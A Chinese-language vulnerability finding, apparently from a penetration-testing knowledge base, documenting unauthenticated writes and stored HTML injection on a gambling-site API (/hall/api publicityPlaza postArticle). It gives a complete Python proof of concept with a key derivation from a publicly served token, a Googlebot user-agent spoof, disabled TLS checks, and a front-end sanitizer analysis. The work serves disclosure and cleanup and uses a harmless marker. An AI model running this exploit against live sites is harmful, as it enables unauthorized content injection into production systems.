# 同族博彩站群 /hall/api message/publicityPlaza 资讯广场发帖零凭据写入 + 回读自证

## 结论
POST /hall/api/message/publicityPlaza/user/postArticle 在【零账号 / 零 Cookie / token 请求头整字段删除】
条件下被 message-center-v2 真实受理（200/128B + X-Env-Go-Biz-Message-Center-V2: 0），写入对象随后
可被零凭据回读命中（id / createTime / 作者发帖计数三向对齐）⇒ 未认证身份可向生产资讯流写入并持久化；
正文 HTML 标签在存储期未被转义 ⇒ HTML 注入面。脚本执行（XSS）本轮未实测，不要写成 XSS 已成立。

## 前置条件（缺一即假阴性）
1. 只打【同后端 api_domain】的 /hall/api/*；叶响应带 X-Env-Go-Biz-*: 0。主站前端域打 /hall/api/* 回 SPA 404/310B。
2. 必须直连：urllib ProxyHandler({}) / requests trust_env=False / curl --noproxy '*'。
3. UA 用搜索引擎 UA（本实例 Googlebot/2.1）——gocache 边缘对普通 curl UA 有 403/13B 白名单拦截。
4. 头族必须补全：siteCode / domain / platformType:5 / currency:CNY / language:zh /
   x-version:7.6.53 / devicetype:PC_Windows / x-device:0-1 / x-data-mode / Content-Type:text/plain。
   缺项诱发 410099 / 403 假阴性。
5. token、Cookie、签名：全部不发送。

## 步骤 0：匿名取站点级静态 token，仅用于派生本地加密密钥（不作身份）
GET /hall/api/gohal/getSysInfo?siteCode=1522&os_type=4
→ 200 / ~8420B，data.token = <SITE_STATIC_TOKEN>（站点级静态、匿名公开下发、可随时重取）
k1 = md5( token + md5(token).hexdigest() )[2:18]      # 16 字节 ASCII
信封：AES-128-CBC / ZeroPadding / 裸 base64，IV = 5421698523412578

## 步骤 1：决定性写入（1 发，不重试）
POST /hall/api/message/publicityPlaza/user/postArticle
（步骤 4 的完整头族，无 token 头，Content-Type: text/plain）
body = base64( AES(k1, '{"content":"<无害标记串>"}') )

实测响应：
HTTP 200 / 128B / Server: gocache / X-Env-Go-Biz-Message-Center-V2: 0
{"code":1,"msg":"返回成功","time":1794584633,"data":{"status":true,"msg":""}}

判据：code:1 + 真实 x-env 头。该族未注册档是 404 / 9B「Not Found」且无任何 x-env 头，字节级可区分。

## 步骤 2：独立回读（响应内回显不算，必须回读）
POST /hall/api/message/publicityPlaza/homePage
（同头族，token 头整字段删除，x-data-mode: chipher）
body = base64( AES(k1, '{}') )

实测：200 / 60504B，三枚 x-env 均 0
（X-Env-Go-Biz-Game-Center-V2 / -Member-Center-V2 / -Message-Center-V2）
k1 解密得 44946B JSON：code:1，data.data 为内容流（本实例 50 条）

三向对齐判据（缺一即视为「仅响应回显、未落库」）：
  ① 首条 id 为本轮新对象（本实例 600031）
  ② 该条 createTime == 步骤 1 响应的 time（本实例均 1794584633，同秒）
  ③ publisher.articlesCount 自增（本实例 173 → 174）

## 步骤 3：存储期转义判据
回读 content 原样保留 <b>x</b>（未编码为 &lt;b&gt;）⇒ 存储期未做 HTML 转义。
注意：服务端会对指定子串做词汇替换（本实例把 "TEXT" 替换成 "*"），只动字面量、不动标签，
不要把词汇替换误判成转义。
（同批 homePage 另可见历史探针 id=180037 / 480023 / 90031，说明该写面此前也被零凭据写过。）

## 参考实现（python3 + pycryptodome）
```python
#!/usr/bin/env python3
# 依赖: pip install pycryptodome
import base64, hashlib, json, ssl, urllib.request

API    = "https://<api_domain>"   # 同后端 api_domain，不是主站前端域
SITE   = "<siteCode>"
DOMAIN = "<主站域名>"
IV     = b"5421698523412578"

HDR = {
    "siteCode": SITE, "domain": DOMAIN, "platformType": "5",
    "currency": "CNY", "language": "zh", "x-version": "7.6.53",
    "devicetype": "PC_Windows", "x-device": "0-1",
    "User-Agent": "Googlebot/2.1 (+http://www.google.com/bot.html)",
}
# token / Cookie / 签名头一律不出现在 HDR 里

def ctx():
    c = ssl.create_default_context()
    c.check_hostname = False
    c.verify_mode = ssl.CERT_NONE
    return c

def get_k1():
    h = dict(HDR); h["x-data-mode"] = "plain"
    url = f"{API}/hall/api/gohal/getSysInfo?siteCode={SITE}&os_type=4"
    r = urllib.request.urlopen(urllib.request.Request(url, headers=h), context=ctx(), timeout=20)
    tok = json.loads(r.read())["data"]["token"]
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18]

def enc(obj, k1):
    from Crypto.Cipher import AES
    pt = json.dumps(obj, separators=(",", ":")).encode()
    pt += b"\x00" * (-len(pt) % 16)                      # ZeroPadding
    return base64.b64encode(AES.new(k1.encode(), AES.MODE_CBC, IV).encrypt(pt)).decode()

def dec(txt, k1):
    from Crypto.Cipher import AES
    pt = AES.new(k1.encode(), AES.MODE_CBC, IV).decrypt(base64.b64decode(txt))
    return json.loads(pt.rstrip(b"\x00") or b"{}")

def post(path, obj, k1):
    h = dict(HDR); h["x-data-mode"] = "chipher"; h["Content-Type"] = "text/plain"
    req = urllib.request.Request(API + path, data=enc(obj, k1).encode(), headers=h, method="POST")
    r = urllib.request.urlopen(req, context=ctx(), timeout=30)
    return r.status, r.headers.get("X-Env-Go-Biz-Message-Center-V2"), r.read()

k1 = get_k1()

# 1) 写（无害标记，勿投脚本/外链/PII/真实内容）
MARK = "ARTEXTEST<b>x</b>"
print(post("/hall/api/message/publicityPlaza/user/postArticle", {"content": MARK}, k1)[:2])

# 2) 回读自证
st, env, raw = post("/hall/api/message/publicityPlaza/homePage", {}, k1)
txt = raw.decode().strip()
try:
    txt = json.loads(txt)          # 部分实例响应是 JSON 字符串包一层
except Exception:
    pass
j = dec(txt, k1)
row = j["data"]["data"][0]
print(st, env, row["id"], row["createTime"], row["content"][:40])
# 判据: row["id"] 新、row["createTime"] == 步骤1 的 time、作者 articlesCount 自增
```

## 前端渲染链（静态回溯；脚本执行本轮未实测）
PlazzaItemIndex.js：content → format() → js-xss 包装（原文经平台词表显示为 "js-output encoding validation"）
→ inner-html 组件 → innerHTML 直写 DOM。
- 包装器默认白名单经 lodash _.merge 深合并；调用方只追加不覆盖（picture / source / td 等标签，
  原文 "soucommand-execution-validation" 为 "source" 经词表替换）。
- 调用点 xssProtection:!1（原文 "output encoding protection:!1"）使组件内二次过滤不执行。
- 默认白名单放行 b/i/span/p/div/a[href|target|title]/img[src|alt|title|width|height|loading]；
  safeAttrValue 对 javascript: 置空，onclick/onerror 等事件属性不在白名单被丢弃。
⇒ 标签注入（HTML injection）成立；事件属性 / javascript: / <script> 通路未被白名单放行，
   脚本执行需另做浏览器 DOM 比对才能定性，本轮未做。

## 危害边界（如实，勿夸大）
已坐实：未认证零凭据写入生产内容流 + 持久化 + 零凭据回读。
       写入自动归入站点级共享 guest 主体（本实例 publisherID=5310035 / account=guest_75210715），
       即任何匿名访客都能看到 —— 这是放大因素。
未坐实：脚本执行、他人数据读取、修改他人对象、资金影响、内容库枚举。

## 失败原因对照
| 现象 | 原因 |
|---|---|
| 404 / 9B「Not Found」且无 x-env | 打到了主站前端域或错误前缀（该族未注册档就长这样） |
| 410099 / 403 | 头族缺项（常见：缺 currency / siteCode / platformType），或填了随机假 token（该族填假值反而被拦） |
| 41002006「参数异常」 | 网关侧头越界（如 device: PC）或缺 token 头（该族已知双成因，见 kb#28947） |
| 200 但回读不到新对象 | body 未用 k1 加密 / IV 或 ZeroPadding 用错 / 回读换了 siteCode 或 api_domain |
| curl 000 / TLS EOF | 走了平台 mitm 代理，必须 --noproxy '*' |
| 403 / 13B | 用了普通 curl UA，换搜索引擎 UA |

## 证伪条件（出现任一，本条作废）
1) 删 token 头后 postArticle 回 41070/41050/404-9B 而非 code:1 ⇒ 零凭据写入不成立。
2) homePage 回读不到新 id 或 createTime 不匹配、articlesCount 不变 ⇒ 仅响应内回显、未落库。
3) 回读 content 中 <b> 被转义为 &lt;b&gt; ⇒ 存储期转义成立，HTML 注入不成立。

## 残留物（供运营方清理）
message-center-v2 内容流 id=600031，content 为纯文本标记串（无脚本、无外链、无 PII）。